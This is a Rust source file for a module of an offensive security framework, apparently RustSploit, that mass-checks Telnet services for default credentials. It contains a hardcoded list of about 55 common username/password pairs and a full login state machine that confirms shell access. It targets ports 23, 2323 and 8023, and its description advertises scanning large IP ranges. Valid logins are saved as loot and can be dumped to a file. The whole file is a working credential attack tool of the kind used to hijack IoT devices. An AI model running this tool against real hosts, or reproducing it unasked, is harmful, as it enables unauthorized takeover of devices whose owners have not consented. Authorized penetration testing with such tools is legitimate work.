use anyhow::{Context, Result};
use std::net::SocketAddr;
use std::time::{Duration, Instant};
use tokio::io::{AsyncReadExt, AsyncWriteExt, BufReader};
use tokio::time::timeout;

use crate::module::{Finding, FindingKind, ModuleCtx, ModuleOutcome};
use crate::utils::{cfg_prompt_int_range, cfg_prompt_output_file, cfg_prompt_yes_no};

use colored::Colorize;

pub(crate) fn info() -> crate::module_info::ModuleInfo {
    crate::module_info::ModuleInfo {
        name: "Telnet Hose (Mass Default Credential Check)".to_string(),
        description: "Rapidly tests default credentials against Telnet services across large IP ranges. Supports mass scanning with concurrent connections and multiple default port checks.".to_string(),
        authors: vec!["RustSploit Contributors".to_string()],
        references: vec![],
        disclosure_date: None,
        rank: crate::module_info::ModuleRank::Normal,
        default_port: Some(23),
    }
}

// Top 3 Telnet Ports
const TELNET_PORTS: &[u16] = &[23, 2323, 8023];

// Default Credentials (user, pass) tuples
const TOP_CREDENTIALS: &[(&str, &str)] = &[
    ("root", "root"),
    ("root", "admin"),
    ("root", "user"),
    ("root", "1234"),
    ("root", "123456"),
    ("root", "password"),
    ("root", "password123"),
    ("root", "default"),
    ("root", "support"),
    ("root", "guest"),
    ("root", ""),
    ("admin", "root"),
    ("admin", "admin"),
    ("admin", "user"),
    ("admin", "1234"),
    ("admin", "123456"),
    ("admin", "password"),
    ("admin", "password123"),
    ("admin", "default"),
    ("admin", "support"),
    ("admin", "guest"),
    ("admin", ""),
    ("user", "root"),
    ("user", "admin"),
    ("user", "user"),
    ("user", "1234"),
    ("user", "123456"),
    ("user", "password"),
    ("user", "password123"),
    ("user", "default"),
    ("user", "support"),
    ("user", "guest"),
    ("user", ""),
    ("support", "root"),
    ("support", "admin"),
    ("support", "user"),
    ("support", "1234"),
    ("support", "123456"),
    ("support", "password"),
    ("support", "password123"),
    ("support", "default"),
    ("support", "support"),
    ("support", "guest"),
    ("support", ""),
    ("guest", "root"),
    ("guest", "admin"),
    ("guest", "user"),
    ("guest", "1234"),
    ("guest", "123456"),
    ("guest", "password"),
    ("guest", "password123"),
    ("guest", "default"),
    ("guest", "support"),
    ("guest", "guest"),
    ("guest", ""),
    ("1234", "1234"),
];

// Keywords to match in help output (must match at least 2)
const HELP_KEYWORDS: &[&str] = &[
    "show", "user", "system", "help", "exit", "quit", "logout", "enable", "config", "command",
    "menu", "admin",
];

// Internal Logic Defaults (user-configurable via prompts)
const DEFAULT_CONNECT_TIMEOUT_MS: u64 = 2000;
const DEFAULT_LOGIN_TIMEOUT_MS: u64 = 6000; // Total time for a login attempt

#[derive(Debug, PartialEq, Clone, Copy)]
enum TelnetState {
    WaitingForBanner,
    SendingUsername,
    WaitingForPasswordPrompt,
    SendingPassword,
    WaitingForResult,
    SendingHelp,
    WaitingForHelpResponse,
}

pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    let target = ctx
        .target
        .as_single()
        .context("telnet_hose requires a single-host target")?;
    // The scheduler hands us one host per call. We try every (port, cred)
    // pair against this single host and emit findings on first success.
    let (host, parsed_port) = crate::utils::creds_helper::parse_host_port(target, 0)?;
    let mut outcome = ModuleOutcome::ok();

    let ports: Vec<u16> = if parsed_port != 0 {
        vec![parsed_port]
    } else {
        TELNET_PORTS.to_vec()
    };

    // Range-clamped i64 prompts converted without truncating `as` casts;
    // the fallback is the prompt default (unreachable while clamped).
    let connect_timeout_ms: u64 = match u64::try_from(
        cfg_prompt_int_range(
            "connect_timeout",
            "Connect timeout (ms)",
            i64::try_from(DEFAULT_CONNECT_TIMEOUT_MS).unwrap_or(2000),
            100,
            30000,
        )
        .await?,
    ) {
        Ok(n) => n,
        Err(e) => {
            tracing::warn!(
                "connect_timeout out of range ({e}); using {DEFAULT_CONNECT_TIMEOUT_MS}"
            );
            DEFAULT_CONNECT_TIMEOUT_MS
        }
    };
    let login_timeout_ms: u64 = match u64::try_from(
        cfg_prompt_int_range(
            "login_timeout",
            "Login timeout (ms)",
            i64::try_from(DEFAULT_LOGIN_TIMEOUT_MS).unwrap_or(6000),
            500,
            60000,
        )
        .await?,
    ) {
        Ok(n) => n,
        Err(e) => {
            tracing::warn!("login_timeout out of range ({e}); using {DEFAULT_LOGIN_TIMEOUT_MS}");
            DEFAULT_LOGIN_TIMEOUT_MS
        }
    };
    let connect_timeout = Duration::from_millis(connect_timeout_ms);
    let login_timeout = Duration::from_millis(login_timeout_ms);

    if ctx.prompt_only {
        return Ok(ModuleOutcome::ok());
    }

    if !crate::utils::is_batch_mode() {
        crate::mprintln!(
            "{}",
            format!(
                "[*] Telnet hose vs {} on {} port(s) × {} default cred pair(s)",
                host,
                ports.len(),
                TOP_CREDENTIALS.len()
            )
            .cyan()
        );
    }

    let mut found_any = false;
    // Every credential found during this run, for the optional results dump.
    let mut found_creds: Vec<(String, u16, String, String)> = Vec::new();
    for &port in &ports {
        if ctx.is_cancelled() {
            break;
        }
        let socket: SocketAddr =
            match crate::utils::network::resolve_host_port_one(&host, port).await {
                Ok(sa) => sa,
                Err(e) => {
                    tracing::debug!(
                        "resolve failed for {}: {e}",
                        crate::utils::network::format_host_port(&host, port)
                    );
                    continue;
                }
            };

        // Quick TCP precheck so we don't iterate 55 cred pairs against a
        // closed port.
        if !crate::utils::tcp_port_open(socket.ip(), socket.port(), connect_timeout).await {
            continue;
        }

        for (user, pass) in TOP_CREDENTIALS {
            if ctx.is_cancelled() {
                break;
            }
            ctx.rate_limit(&host).await;
            match try_telnet_login_hose(&socket, user, pass, connect_timeout, login_timeout).await {
                Ok(true) => {
                    let host_port = crate::utils::network::format_host_port(&host, port);
                    crate::mprintln!(
                        "{}",
                        format!(
                            "[+] valid telnet creds for {} @ {} (password redacted)",
                            user, host_port
                        )
                        .green()
                        .bold()
                    );
                    let payload = serde_json::json!({
                        "service": "telnet",
                        "host": host,
                        "port": port,
                        "username": user,
                        "password": pass,
                    });
                    match crate::loot::store_loot(
                        &host,
                        "credential",
                        &format!("telnet {}:{}@{}", user, pass, host_port),
                        serde_json::to_string(&payload)
                            .unwrap_or_else(|e| {
                                tracing::warn!("JSON serialization failed: {e}");
                                String::new()
                            })
                            .as_bytes(),
                        "creds/generic/telnet_hose",
                    )
                    .await
                    {
                        Some(id) => crate::mprintln!("    loot id: {}", id.dimmed()),
                        None => {
                            crate::meprintln!("[!] Failed to persist credential to loot store")
                        }
                    }
                    crate::workspace::track_service(&host, port, "tcp", "telnet", None).await;
                    outcome.findings.push(Finding {
                        target: host.clone(),
                        kind: FindingKind::Credential,
                        message: format!("telnet login valid for {} @ {}", user, host_port),
                        // Finding data must not carry the plaintext secret;
                        // the loot payload above is the credential store copy.
                        data: Some(serde_json::json!({
                            "service": "telnet",
                            "host": host,
                            "port": port,
                            "username": user,
                            "password": "[redacted]",
                        })),
                    });
                    found_any = true;
                    found_creds.push((host.clone(), port, user.to_string(), pass.to_string()));
                    break;
                }
                Ok(false) => continue,
                Err(e) => {
                    tracing::debug!(host = %host, port, "telnet login attempt errored: {e:#}");
                    continue;
                }
            }
        }
        if found_any {
            break;
        }
    }

    // Optional: prompt to dump matched creds to a file (operator-driven,
    // cached across hosts in batch mode). Prompt/open failures are logged,
    // never silently swallowed — the old `if let Ok(path)` let-chain dropped
    // a failed prompt on the floor with no diagnostic.
    if found_any && !crate::utils::is_batch_mode() {
        let want_file = match cfg_prompt_yes_no(
            "save_results",
            "Save successful credentials to a file?",
            false,
        )
        .await
        {
            Ok(v) => v,
            Err(e) => {
                tracing::debug!("save_results prompt failed: {e}");
                false
            }
        };
        if want_file {
            match cfg_prompt_output_file("output_file", "Output path", "telnet_hose_results.txt")
                .await
            {
                Ok(path) => {
                    // Write the results the operator asked for (0600, atomic write).
                    let mut content = String::new();
                    for (host, port, user, pass) in &found_creds {
                        let hp = crate::utils::network::format_host_port(host, *port);
                        content.push_str(&format!("{hp} {user}:{pass}\n"));
                    }
                    let path_clone = path.clone();
                    let write_res = tokio::task::spawn_blocking(move || {
                        crate::utils::persistence::atomic_write_private(
                            std::path::Path::new(&path_clone),
                            content.as_bytes(),
                        )
                    })
                    .await;
                    match write_res {
                        Ok(Ok(())) => {
                            crate::mprintln!(
                                "{}",
                                format!("[+] {} result(s) saved to '{}'", found_creds.len(), path)
                                    .green()
                            );
                        }
                        Ok(Err(e)) => {
                            crate::meprintln!("[!] Could not write '{}': {e:#}", path);
                        }
                        Err(e) => {
                            crate::meprintln!("[!] Save task failed for '{}': {}", path, e);
                        }
                    }
                }
                Err(e) => {
                    crate::meprintln!("[!] Could not resolve an output path: {e:#}");
                }
            }
        }
    }

    Ok(outcome)
}

// Simplified & Optimized Telnet Login for Hose
// Wrapper for retry logic
/// Public wrapper for sibling modules (e.g. `telnet_bruteforce`) that want
/// to run a single login attempt without re-implementing the IAC state
/// machine. The two-attempt retry is preserved.
pub(crate) async fn try_login(
    socket: &SocketAddr,
    username: &str,
    password: &str,
    connect_timeout: Duration,
    login_timeout: Duration,
) -> Result<bool> {
    // CRLF injection guard: credentials are written as bare protocol lines.
    if username.contains(['\r', '\n']) || password.contains(['\r', '\n']) {
        anyhow::bail!("credential contains CR/LF — rejected (protocol injection guard)");
    }
    try_telnet_login_hose(socket, username, password, connect_timeout, login_timeout).await
}

async fn try_telnet_login_hose(
    socket: &SocketAddr,
    username: &str,
    password: &str,
    connect_timeout: Duration,
    login_timeout: Duration,
) -> Result<bool> {
    // Attempt 1: Standard (try to detect, fallback to User+Pass)
    let (success, banner_seen) = do_telnet_session(
        socket,
        username,
        password,
        false,
        connect_timeout,
        login_timeout,
    )
    .await?;
    if success {
        return Ok(true);
    }

    // If we failed AND never saw a proper banner (blind/silence), retry with Password Only
    if !banner_seen {
        // Attempt 2: Blind Password Only
        let (success_retry, _) = do_telnet_session(
            socket,
            username,
            password,
            true,
            connect_timeout,
            login_timeout,
        )
        .await?;
        if success_retry {
            return Ok(true);
        }
    }

    Ok(false)
}

// Inner session logic
async fn do_telnet_session(
    socket: &SocketAddr,
    username: &str,
    password: &str,
    force_password_only: bool,
    connect_timeout: Duration,
    login_timeout: Duration,
) -> Result<(bool, bool)> {
    // returns (success, banner_detected)

    let stream = match crate::utils::network::tcp_connect_addr(*socket, connect_timeout).await {
        Ok(s) => s,
        // A transport failure is not an auth verdict — surface it as an error
        // so the engine retries and reports it instead of typing every
        // credential as definitively rejected.
        Err(e) => {
            return Err(anyhow::anyhow!("telnet connect to {socket} failed: {e}"));
        }
    };

    let (reader, mut writer) = tokio::io::split(stream);
    let mut reader = BufReader::new(reader);
    let mut buf = [0u8; 1024];

    // State Machine
    let mut state = TelnetState::WaitingForBanner;
    let start = Instant::now();
    let max_duration = login_timeout;
    let mut banner_detected = false;

    while start.elapsed() < max_duration {
        // Simple Read with Timeout
        let read_future = reader.read(&mut buf);
        let n = match timeout(Duration::from_millis(1500), read_future).await {
            // EOF / read error: no rejection was observed, so this is a
            // transport outcome (server closed, throttled, or reset) — not a
            // definitive wrong-credential verdict.
            Ok(Ok(0)) => {
                return Err(anyhow::anyhow!(
                    "telnet: connection closed by peer before a reply (EOF)"
                ));
            }
            Ok(Ok(n)) => n,
            Ok(Err(e)) => {
                tracing::debug!("telnet read error: {e}");
                return Err(anyhow::anyhow!("telnet read error: {e}"));
            }
            Err(e) => {
                tracing::debug!("timeout: {e}");
                // Read Timeout logic

                // If waiting for banner and timed out -> No Banner Detected
                if state == TelnetState::WaitingForBanner {
                    // Decide action based on mode
                    if force_password_only {
                        state = TelnetState::SendingPassword;
                    } else {
                        state = TelnetState::SendingUsername;
                    }
                    continue;
                }

                if state == TelnetState::WaitingForResult
                    || state == TelnetState::WaitingForHelpResponse
                {
                    // Timeout waiting for result/help is INCONCLUSIVE (slow
                    // device, throttling, dropped line) — not a definitive
                    // rejection. Surface it as an error so the caller retries
                    // instead of typing the credential as wrong.
                    return Err(anyhow::anyhow!(
                        "telnet: timed out waiting for login result — inconclusive"
                    ));
                }

                continue;
            }
        };

        // Strip Telnet IAC (Interpret As Command) sequences per RFC 854.
        // Telnet servers intersperse binary option negotiation (0xFF followed
        // by 1 or 2 bytes) with login banner text. from_utf8_lossy mangles
        // these into replacement characters, breaking pattern matching.
        let data = buf.get(..n).unwrap_or(&[]);
        let cleaned: Vec<u8> = {
            let mut out = Vec::with_capacity(data.len());
            let mut i = 0usize;
            while let Some(&byte) = data.get(i) {
                if byte == 0xFF {
                    if let Some(&cmd) = data.get(i + 1) {
                        i += 2; // skip IAC + command
                        if cmd == 0xFA {
                            // SB (subnegotiation begin)
                            // Skip until IAC SE (0xFF 0xF0) or end of buffer
                            let mut found_se = false;
                            while let (Some(&b0), Some(&b1)) = (data.get(i), data.get(i + 1)) {
                                if b0 == 0xFF && b1 == 0xF0 {
                                    i += 2;
                                    found_se = true;
                                    break;
                                }
                                i += 1;
                            }
                            if !found_se {
                                i = data.len();
                            }
                        } else if (0xFB..=0xFE).contains(&cmd) && data.get(i).is_some() {
                            // WILL / WONT / DO / DONT take a 1-byte option argument.
                            i += 1;
                        }
                    } else {
                        out.push(byte);
                        i += 1;
                    }
                } else {
                    out.push(byte);
                    i += 1;
                }
            }
            out
        };
        let s = String::from_utf8_lossy(&cleaned);
        let lower = s.to_lowercase();

        // Handle current state
        match state {
            TelnetState::WaitingForBanner => {
                if lower.contains("pass") || lower.contains("word") {
                    banner_detected = true;
                    state = TelnetState::SendingPassword;
                } else if lower.contains("login")
                    || lower.contains("user")
                    || lower.contains("name")
                {
                    banner_detected = true;
                    state = TelnetState::SendingUsername;
                }
            }
            TelnetState::SendingUsername
                // Should not happen here if we just transitioned,
                // but if we are reading response after sending user:
                if lower.contains("pass") || lower.contains("word") => {
                    state = TelnetState::SendingPassword;
            }
            TelnetState::WaitingForPasswordPrompt
                if lower.contains("pass") || lower.contains("word") => {
                    state = TelnetState::SendingPassword;
            }
            TelnetState::WaitingForResult => {
                if lower.contains("incorrect")
                    || lower.contains("fail")
                    || lower.contains("denied")
                    || lower.contains("error")
                {
                    return Ok((false, banner_detected));
                }

                if lower.contains('#')
                    || lower.contains('$')
                    || (lower.contains('>') && !lower.contains(">>"))
                    || lower.contains("welcome")
                {
                    state = TelnetState::SendingHelp;
                }
            }
            TelnetState::WaitingForHelpResponse => {
                let mut match_count = 0;
                for kw in HELP_KEYWORDS {
                    if lower.contains(kw) {
                        match_count += 1;
                    }
                }
                if match_count >= 2 {
                    return Ok((true, banner_detected));
                }
            }
            _ => {}
        }

        // Perform Writes if needed
        match state {
            TelnetState::SendingUsername => {
                if let Err(e) = writer
                    .write_all(format!("{}\r\n", username).as_bytes())
                    .await
                {
                    crate::meprintln!("[!] Username write error: {}", e);
                    return Err(anyhow::anyhow!("telnet username write error: {e}"));
                }
                tokio::time::sleep(Duration::from_secs(2)).await;
                state = TelnetState::WaitingForPasswordPrompt;
            }
            TelnetState::SendingPassword => {
                if let Err(e) = writer
                    .write_all(format!("{}\r\n", password).as_bytes())
                    .await
                {
                    crate::meprintln!("[!] Password write error: {}", e);
                    return Err(anyhow::anyhow!("telnet password write error: {e}"));
                }
                state = TelnetState::WaitingForResult;
            }
            TelnetState::SendingHelp => {
                if let Err(e) = writer.write_all(b"help\r\n").await {
                    // A failed write is NOT evidence of a working session — the
                    // sibling arms below correctly return `false` here.
                    crate::meprintln!("[!] Help write error: {}", e);
                    return Ok((false, banner_detected));
                }
                state = TelnetState::WaitingForHelpResponse;
            }
            _ => {}
        }
    }

    // Ran out of `login_timeout` without a conclusion: transport/timeout, not
    // an observed rejection.
    Err(anyhow::anyhow!(
        "telnet login attempt against {socket} timed out after {:?} without a reply",
        max_duration
    ))
}

crate::register_native_module!(
    crate::module::Category::Creds,
    "generic/telnet_hose",
    native
);
